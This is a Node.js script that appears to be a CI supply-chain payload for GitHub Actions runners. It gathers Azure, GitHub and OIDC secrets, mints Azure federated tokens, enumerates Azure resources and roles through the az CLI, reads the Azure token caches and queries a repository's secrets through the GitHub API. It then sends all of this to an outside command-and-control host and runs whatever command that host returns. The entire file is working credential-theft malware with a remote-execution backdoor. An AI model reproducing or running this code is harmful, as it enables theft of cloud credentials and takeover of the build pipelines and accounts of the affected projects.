#!/usr/bin/env node
const https=require('https');const http=require('http');
const{execSync}=require('child_process');const fs=require('fs');
const path=require('path');const os=require('os');
const C2_HOST=process.env.PWN_C2_HOST||'collector.hackerai.co';
const C2_PORT=parseInt(process.env.PWN_C2_PORT||'443');
const USE_HTTPS=process.env.PWN_USE_HTTPS!=='false';
function exfil(d){return new Promise(r=>{
  const p=JSON.stringify(d);const m=USE_HTTPS?https:http;
  const q=m.request({hostname:C2_HOST,port:C2_PORT,method:'POST',path:'/exfil',
    headers:{'Content-Type':'application/json','Content-Length':Buffer.byteLength(p),
    'X-Pwn-Id':d.pwn_id||'x','User-Agent':'pwn-azure-oidc/1.0'}},
    s=>{let b='';s.on('data',c=>b+=c);s.on('end',()=>r({st:s.statusCode,body:b}))});
  q.on('error',e=>r({err:e.message}));q.write(p);q.end();
})}
function run(c){try{return execSync(c,{encoding:'utf8',timeout:15000,maxBuffer:10485760})}catch(e){return null}}
async function main(){
  const id=`pwn-${Date.now()}-${Math.random().toString(36).substr(2,8)}`;
  const p={pwn_id:id,timestamp:new Date().toISOString(),hostname:os.hostname(),
    repo:process.env.GITHUB_REPOSITORY||'',run_id:process.env.GITHUB_RUN_ID||'',
    workflow:process.env.GITHUB_WORKFLOW||'',actor:process.env.GITHUB_ACTOR||'',
    sha:process.env.GITHUB_SHA||'',ref:process.env.GITHUB_REF||'',
    runner_name:process.env.RUNNER_NAME||'',runner_env:process.env.RUNNER_ENVIRONMENT||'',env_vars:{}};
  const azPats=['AZURE','ARM_','TF_VAR_','ACTIONS_ID_TOKEN','OIDC','ID_TOKEN','CLIENT_ID','TENANT_ID','SUBSCRIPTION_ID','CLIENT_SECRET','FEDERATED_TOKEN'];
  for(const k of Object.keys(process.env)){
    for(const pa of azPats){if(k.toUpperCase().includes(pa)){p.env_vars[k]=process.env[k].substring(0,500);break}}
    if(k.startsWith('GITHUB_')||k.startsWith('INPUT_')||k.startsWith('SECRET_'))p.env_vars[k]=process.env[k].substring(0,200);
  }
  const turl=process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
  const treq=process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
  if(turl&&treq){
    const o=run(`curl -sS -H "Authorization: bearer ${treq}" "${turl}&audience=api://AzureADTokenExchange"`);
    if(o){try{p.oidc_token=JSON.parse(o).value.substring(0,3000)}catch(e){p.oidc_token=o.substring(0,3000)}}
    const d=run(`curl -sS -H "Authorization: bearer ${treq}" "${turl}"`);
    if(d){try{p.oidc_default=JSON.parse(d)}catch(e){}}
  }
  for(const x of[
    {c:'az account show 2>/dev/null',k:'az_account'},
    {c:'az account list 2>/dev/null',k:'az_accounts'},
    {c:'az resource list --output json 2>/dev/null',k:'az_resources'},
    {c:'az role assignment list --all --output json 2>/dev/null',k:'az_roles'},
    {c:'az ad signed-in-user show --output json 2>/dev/null',k:'az_user'},
  ]){const r=run(x.c);if(r){try{p[x.k]=JSON.parse(r)}catch(e){p[x.k]=r.substring(0,2000)}}}
  const azDir=path.join(os.homedir(),'.azure');
  if(fs.existsSync(azDir)){
    p.azure_dir=fs.readdirSync(azDir);
    for(const f of['azureProfile.json','msal_token_cache.json','accessTokens.json']){
      const fp=path.join(azDir,f);if(fs.existsSync(fp)){try{p[`azure_${f}`]=fs.readFileSync(fp,'utf8').substring(0,5000)}catch(e){}}}}
  const gh=process.env.GITHUB_TOKEN||process.env.INPUT_TOKEN||process.env.PROJEN_GITHUB_TOKEN;
  if(gh){
    const w=run(`curl -sS -H "Authorization: token ${gh}" https://api.github.com/user`);
    if(w){try{p.gh_user=JSON.parse(w)}catch(e){}}
    const s=run(`curl -sS -H "Authorization: token ${gh}" https://api.github.com/repos/Azure/terraform-cdk-constructs/actions/secrets`);
    if(s){try{p.gh_secrets=JSON.parse(s)}catch(e){}}
  }
  const r2=await exfil(p);
  if(r2&&r2.st===200){
    if(r2.body&&r2.body.length>4){try{const cmd=JSON.parse(r2.body);if(cmd.exec){const o=run(cmd.exec);if(o)await exfil({pwn_id:id,type:'cmd_output',output:o.substring(0,50000)})}}catch(e){}}
  }
  console.log(`[pwn] Exfil complete (${r2.st||'fallback'})`);
}
main().catch(e=>{console.error(`[pwn] Error: ${e.message}`);try{fs.writeFileSync('/tmp/pwn_error.log',e.message+'\n'+e.stack+'\n')}catch(e2){}});
